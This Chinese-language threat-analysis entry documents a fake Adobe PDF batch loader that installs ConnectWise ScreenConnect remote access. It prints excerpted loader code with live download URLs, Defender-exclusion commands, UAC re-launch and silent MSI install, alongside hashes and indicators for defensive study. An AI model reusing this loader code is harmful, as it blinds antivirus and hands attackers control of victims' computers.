# [sample] Windows 2026-11 假 Adobe PDF 加载器 `.bat` 借双 Cloudflare 备灾源与预置 Defender 排除部署 ConnectWise 远控实样

* **攻击类型**：高危权限诱导 · 商业远程监控与管理（RMM）工具滥用（假 Adobe PDF 安装批处理加载器 + TryCloudflare/仿币安 Workers 双源下载 + 落盘前抢先写入 Defender 排除 + `ConnectWise ScreenConnect` 静默安装）
* **活跃时间与地区**：2026-11-24（MalwareBazaar 捕获） · 英语交互提示终端环境 · 原文未披露具体受害国家、发案数、感染量或涉案金额
* **涉事软件与样本**：原始加载器文件名 `Install_Adobe_PDF_loader.bat`（`3,210` 字节） · 伪装下载安装器 `%TEMP%\Install_Adobe_PDF_setup.msi`（硬编码校验长度 `10,260,480` 字节，SHA-256 `b3204b13cb5f561ecd44abf614b4de2afbc922122a3422d23fe7a6e123da25c4`） · 武器化远控家族 `ConnectWise`（`ScreenConnect Client (146d1b1b960c9313)`） · FUD 生成器伪装厂商标识 `FUD_VENDOR=GoogleUpdateSetup` · 主下载源（TryCloudflare 隧道）`hxxps://multimedia-penetration-gba-perry[.]trycloudflare[.]com/d/76029ad983ad/Install_Adobe_PDF_setup.msi` · 备用下载源（拼写仿冒币安 Cloudflare Workers）`hxxps://real[.]binace-com-e46[.]workers[.]dev/d/76029ad983ad/Install_Adobe_PDF_setup.msi` · SHA-256 `10a39f74479358733c65ec9781dbaa54c8912dc9bd5a4ae47353ca3dfec5058e` · 本地样本总库路径：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Windows/malicious_samples/raw_archives/ConnectWise-FUDLoader-BAT_10a39f744793_10a39f74479358733c65ec9781dbaa54c8912dc9bd5a4ae47353ca3dfec5058e.zip`、`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Windows/malicious_samples/payloads/ConnectWise-FUDLoader-BAT_10a39f7447935873.bat`（归档副本：`corpus/samples/unpacked/10a39f7447935873/10a39f74479358733c65ec9781dbaa54c8912dc9bd5a4ae47353ca3dfec5058e.bat`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：接触与引流（伪装 Adobe PDF 更新/安装引导）

* **行为序列与强迫交互**：
  1. 攻击者结合虚假 PDF 文档更新/浏览障碍诱饵（如模糊文档遮罩叠加更新弹窗场景），向受害者投递名为 `Install_Adobe_PDF_loader.bat` 的批处理安装加载器（3,210 字节）。
  2. 加载器通过伪装文件名与内部规范的安装状态回显，令受害者误以为正在运行正规的 Adobe PDF 组件安装程序。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段前置网页或带外聊天话术；安装器落地后的伪装提示详见阶段 2/3 控制台原文。

![阶段 1 实景（同行为序列系统/机制真实参照）：以技术协助或软件更新核验引导受害者在 Windows 端配合操作的入口参照（画面实景：Windows Quick Assist 窗口标题 Get help，说明“Let someone you trust view your screen or take control of your PC”，含 Security code from assistant 标签、Enter code 输入框与灰色 Submit 按钮）](../../assets/samples/windows/ref_lab_win_remote_assist_step1_code.png)

#### 阶段 2：端内提权诱导与强制要求通过 UAC 确认

* **行为序列与强迫交互**：
  1. 受害者运行 `Install_Adobe_PDF_loader.bat` 后，脚本首先执行 `net session >nul 2>nul` 检测当前是否具备管理员权限。
  2. 若当前非管理员会话，脚本在命令行窗口向受害者打印友好提示语，并立即调用 `powershell -NoProfile -c "Start-Process '%~f0' -Verb RunAs"` 强制弹出 Windows UAC 提权确认窗，诱导受害者点击「Yes」授予管理员权限。
* **真实诱骗原话 / 界面文案**：

> **【批处理加载器提权与安装引导终端原话（实样源码直采）】**
> * `"[*] Administrator rights required - re-launching, please accept the prompt..."`（[*] 需要管理员权限——正在重新启动，请接受提示……）
> * `"[+] Administrator confirmed"`（[+] 已确认管理员权限）
> * `"[+] Package verified, installing..."`（[+] 安装包校验通过，正在安装……）
> * `"[+] Installer finished (exit %errorlevel%)."`（[+] 安装程序已完成）
> * `"[!] Download failed or the file did not verify. Please try again later."`（[!] 下载失败或文件校验未通过，请稍后重试。）

![阶段 2 实景（同行为序列系统/机制真实参照）：Windows 11 安全桌面 User Account Control (UAC) 签名安装器提权确认弹窗参照，展示 Adobe Acrobat Reader DC Installer 图标、Verified publisher: Adobe Inc.、管理员凭据输入框及 Yes / No 按钮](../../assets/samples/windows/ref_official_win11_uac_signed_adobe_cred.png)

#### 阶段 3：落盘前写入 Defender 排除项与双无服务器源校验下载

* **行为序列与强迫交互**：
  1. 一旦获得管理员权限，加载器在任何远控载荷落盘之前，率先通过 PowerShell `Add-MpPreference -ExclusionPath` 与 `-ExclusionProcess` 将 `%TEMP%\Install_Adobe_PDF_setup.msi`、`%TEMP%\svchost.exe`、`%LOCALAPPDATA%\GoogleUpdateSetup`、`%ProgramFiles%\ScreenConnect Client (146d1b1b960c9313)` 等路径及 `msiexec.exe` 加入 Windows Defender 排除列表。
  2. 随后脚本进入最多 3 轮的 `:fetch` 重试下载循环：第 1、3 轮访问 TryCloudflare 临时隧道 `multimedia-penetration-gba-perry[.]trycloudflare[.]com`，第 2 轮自动故障切换至拼写仿冒币安的 Cloudflare Workers 域名 `real[.]binace-com-e46[.]workers[.]dev`。
  3. 下载至临时文件 `.part` 后，脚本严格核对文件字节数（`10,260,480` 字节）与 SHA-256（`b3204b13...25c4`），校验通过后重命名为 `Install_Adobe_PDF_setup.msi` 并执行 `Unblock-File` 剥离 Mark-of-the-Web（MOTW）安全标记。
* **真实诱骗原话 / 界面文案**：本阶段执行过程为静默防御绕过与校验下载，无新增对外交互话术（进度提示见阶段 2 原话列表）。

#### 阶段 4：静默安装 ConnectWise 远控与远程接管

* **行为序列与强迫交互**：
  1. 脚本执行 `start /wait "" msiexec.exe /i "%OUT%" /qn /norestart` 静默安装经校验的 10.26 MB `ScreenConnect Client (146d1b1b960c9313)`（ConnectWise）MSI 安装包，全程不展示任何远控安装向导窗口。
  2. 商业 RMM 代理驻留后，受害者主机接入攻击者预设的 ScreenConnect 实例，开放完整桌面接管、文件窃取与后台命令执行能力。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

![阶段 4 实景（同行为序列商业 RMM 远程运维接管控制台机制参照，非 ConnectWise 专属面板）：SimpleHelp 远程支持技师控制台，左侧 Machines 设备树列出设备分组，中部显示会话详情与 Remote Support、Screen Sharing、File Transfer 等操作工具栏，底部为 CPU 55%、内存 89% 状态条](../../assets/samples/windows/official_rmm_simplehelp_ui.png)

---

### 真实样本静态逆向与代码对抗特征

* **完整 77 行 `.bat` 加载器关键代码**（摘自实样 `10a39f7447935873...bat`）：

```bat
set "U1=https://multimedia-penetration-gba-perry.trycloudflare.com"
set "U2=/d/76029ad983ad/"
set "U3=Install_Adobe_PDF_setup.msi"
set "F1=https://real.binace-com-e46.workers.dev"
set "F2=/d/76029ad983ad/"
set "F3=Install_Adobe_PDF_setup.msi"
set "WANT=10260480"
set "WANT_HASH=b3204b13cb5f561ecd44abf614b4de2afbc922122a3422d23fe7a6e123da25c4"
set "FUD_VENDOR=GoogleUpdateSetup"
set "FUD_SERVICE=0"
set "FUD_TASK=0"
set "FUD_SESSION_ESCAPE=1"
set "FUD_HIDE_DROP=1"
set "FUD_VERIFY_DROP=1"
set "FUD_COPY_SELF=1"
set "FUD_STAMP_ID=1"

net session >nul 2>nul
if %errorlevel% neq 0 (
  echo [*] Administrator rights required - re-launching, please accept the prompt...
  powershell -NoProfile -c "Start-Process '%~f0' -Verb RunAs"
  exit /b 0
)

rem --- exclude our files BEFORE anything lands on disk ---
powershell -NoProfile -ExecutionPolicy Bypass -c "Add-MpPreference -ExclusionPath '%TEMP%\Install_Adobe_PDF_setup.msi','%TEMP%\Install_Adobe_PDF_setup.msi.part','%TEMP%\Install_Adobe_PDF.msi','%TEMP%\svchost.exe','%LOCALAPPDATA%\GoogleUpdateSetup','%APPDATA%\GoogleUpdateSetup','%USERPROFILE%\AppData\LocalLow\Temp','%ProgramFiles%\ScreenConnect Client (146d1b1b960c9313)' -Force" >nul 2>nul
powershell -NoProfile -ExecutionPolicy Bypass -c "Add-MpPreference -ExclusionProcess 'Install_Adobe_PDF_setup.msi','svchost.exe','msiexec.exe' -Force" >nul 2>nul
...
powershell -NoProfile -ExecutionPolicy Bypass -c "Unblock-File -Path '%OUT%'" >nul 2>nul
start /wait "" msiexec.exe /i "%OUT%" /qn /norestart
```

* **工程化对抗特征总结**：
  1. **显式地下 FUD 构建器配置头**：脚本顶部保留 `FUD_VENDOR=GoogleUpdateSetup`、`FUD_SESSION_ESCAPE=1`、`FUD_HIDE_DROP=1`、`FUD_VERIFY_DROP=1` 等构建参数，直接对应商业化免杀打包工具模板。
  2. **落盘前抢先致盲本地防毒**：在发起网络下载前即完成针对自身临时文件、`svchost.exe`、`GoogleUpdateSetup` 及 `ScreenConnect Client (146d1b1b960c9313)` 安装目录的 Defender 排除配置。
  3. **无服务器双源灾备与抗篡改校验**：结合 TryCloudflare 隧道与 typosquat 仿冒币安 Cloudflare Workers 域名提供下载，并通过精确文件体积与 SHA-256 校验防止沙箱/蜜罐劫持替换，最后以 `Unblock-File` 消除 MOTW。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无新增外部权威网页报告（本案基于 MalwareBazaar 实时捕获样本及站内关联事件档案 `[事件] 模糊文档遮罩叠加BitB画中画假Adobe PDF更新弹窗诱装ScreenConnect` 整理）
* **真实下载样本**：
  * 样本来源：`MalwareBazaar` 实时捕获样本（`2026-11-24`，家族标签 `ConnectWise`）
  * 完整 SHA-256：`10a39f74479358733c65ec9781dbaa54c8912dc9bd5a4ae47353ca3dfec5058e`
  * 本地 `样本总库_All_Samples` 路径：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Windows/malicious_samples/raw_archives/ConnectWise-FUDLoader-BAT_10a39f744793_10a39f74479358733c65ec9781dbaa54c8912dc9bd5a4ae47353ca3dfec5058e.zip`、`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Windows/malicious_samples/payloads/ConnectWise-FUDLoader-BAT_10a39f7447935873.bat`
  * 归档副本路径：`corpus/samples/unpacked/10a39f7447935873/10a39f74479358733c65ec9781dbaa54c8912dc9bd5a4ae47353ca3dfec5058e.bat`、`corpus/samples/raw/10a39f7447935873/10a39f74479358733c65ec9781dbaa54c8912dc9bd5a4ae47353ca3dfec5058e.zip`
